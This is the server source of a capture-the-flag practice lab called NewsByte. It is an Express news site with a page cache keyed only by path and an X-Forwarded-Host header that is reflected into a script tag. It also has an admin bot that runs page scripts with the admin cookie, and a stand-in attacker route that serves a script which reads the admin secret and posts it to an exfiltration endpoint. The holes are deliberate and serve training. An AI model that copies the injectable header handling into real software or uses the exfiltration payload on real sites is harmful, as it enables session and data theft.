const crypto = require('crypto');
const express = require('express');
const { JSDOM } = require('jsdom');

const PORT = Number(process.env.PORT || 8080);
const BASE = `http://127.0.0.1:${PORT}`;
const FLAG = 'FLAG(c4ch3_p01s0n1ng_1nj3cts_th3_p4g3)';

const users = {
  'admin@newsbyte.test': { email: 'admin@newsbyte.test', password: crypto.randomBytes(24).toString('hex'), role: 'admin' }
};
const sessions = new Map();
const exfil = [];

const articles = [
  { id: 1, title: 'Local dev finds 16 practice labs', body: 'The BountyLab project keeps growing.' },
  { id: 2, finds: 2, title: 'Docker tips for security folks', body: 'Bind to loopback, always.' },
  { id: 3, title: 'Why writeups matter', body: 'A bug is worth nothing without a report.' }
];

const app = express();
app.use(express.json());
app.use(express.static(`${__dirname}/public`));

// ---------------------------------------------------------------- cache
// A tiny page cache keyed ONLY by path (like a misconfigured CDN).
const cache = new Map(); // path -> { body, at }
const CACHE_TTL_MS = 120_000;

function cached(req, res, render) {
  const key = req.path; // SECURITY: headers and query are not part of the key
  const hit = cache.get(key);
  if (hit && Date.now() - hit.at < CACHE_TTL_MS) {
    res.setHeader('X-Cache', 'HIT');
    return res.type('html').send(hit.body);
  }
  const body = render();
  cache.set(key, { body, at: Date.now() });
  res.setHeader('X-Cache', 'MISS');
  res.type('html').send(body);
}

function layout(req, title, content) {
  // SECURITY: the host comes from a header and ends up in the page.
  const host = req.headers['x-forwarded-host'] || req.headers.host;
  return `<!doctype html><html lang="en"><head><meta charset="utf-8">
  <title>${title} · NewsByte</title>
  <link rel="canonical" href="http://${host}${req.path}">
  <meta property="og:url" content="http://${host}${req.path}">
  <link rel="stylesheet" href="/style.css">
  </head><body>
  <header><a href="/">News<span>Byte</span></a></header>
  <main>${content}</main>
  <script src="http://${host}/static/analytics.js"></script>
  </body></html>`;
}

app.get('/', (req, res) => {
  cached(req, res, () =>
    layout(
      req,
      'Home',
      `<h2>Today</h2>${articles
        .map((a) => `<article><h3><a href="/article/${a.id}">${a.title}</a></h3><p>${a.body}</p></article>`)
        .join('')}`
    )
  );
});

app.get('/health', (req, res) => {
  res.type('text/plain').send('ok');
});

app.get('/article/:id', (req, res) => {
  const article = articles.find((a) => a.id === Number(req.params.id));
  if (!article) return res.status(404).send('not found');
  cached(req, res, () =>
    layout(req, article.title, `<h2>${article.title}</h2><p>${article.body}</p><p><a href="/">back</a></p>`)
  );
});

// The "analytics" script the page loads from the host it was told about.
app.get('/static/analytics.js', (req, res) => {
  res.type('application/javascript').send('console.log("newsbyte analytics");');
});

// The attacker's server (a path on this lab, standing in for their host).
app.get('/evil/static/analytics.js', (req, res) => {
  res.type('application/javascript').send(
    `fetch('/api/admin/secret').then(r => r.text()).then(t => fetch('/api/exfil', { method: 'POST', body: t }));`
  );
});

app.post('/api/exfil', express.text({ type: '*/*' }), (req, res) => {
  exfil.push(String(req.body || '').slice(0, 500));
  res.json({ ok: true });
});

app.get('/api/exfil', (req, res) => {
  res.json({ data: exfil });
});

function currentUser(req) {
  const header = req.headers.authorization || '';
  const token = header.startsWith('Bearer ') ? header.slice(7) : '';
  const email = sessions.get(token) || sessions.get(cookieSid(req));
  return email ? users[email] : null;
}
function cookieSid(req) {
  for (const part of (req.headers.cookie || '').split(';')) {
    const [key, ...rest] = part.trim().split('=');
    if (key === 'sid') return rest.join('=');
  }
  return '';
}

app.get('/api/admin/secret', (req, res) => {
  const user = currentUser(req);
  if (!user || user.role !== 'admin') return res.status(403).json({ error: 'admin only' });
  res.type('text/plain').send(FLAG);
});

// --------------------------------------------------------- admin bot
const adminSid = crypto.randomUUID();
sessions.set(adminSid, 'admin@newsbyte.test');

app.post('/api/report', async (req, res) => {
  const url = String((req.body && req.body.url) || `${BASE}/`);
  if (!url.startsWith(`${BASE}/`)) {
    return res.status(400).json({ error: `url must start with ${BASE}/` });
  }
  try {
    const html = await (await fetch(url, { headers: { cookie: `sid=${adminSid}` } })).text();
    const dom = new JSDOM(html, {
      url,
      runScripts: 'dangerously',
      resources: new (class extends require('jsdom').ResourceLoader {
        fetch(link, options) {
          return super.fetch(link, {
            ...options,
            headers: { ...(options && options.headers), cookie: `sid=${adminSid}` }
          });
        }
      })(),
      beforeParse(window) {
        window.fetch = (input, init = {}) =>
          fetch(new URL(input, url).toString(), {
            ...init,
            headers: { ...(init.headers || {}), cookie: `sid=${adminSid}` }
          });
      }
    });
    await new Promise((resolve) => setTimeout(resolve, 1800));
    dom.window.close();
    res.json({ visited: url });
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

// For the player: inspect the cache.
app.get('/debug/cache', (req, res) => {
  res.json({
    entries: [...cache.entries()].map(([path, entry]) => ({
      path,
      ageMs: Date.now() - entry.at,
      preview: entry.body.slice(0, 160)
    }))
  });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`newsbyte on :${PORT}`);
});
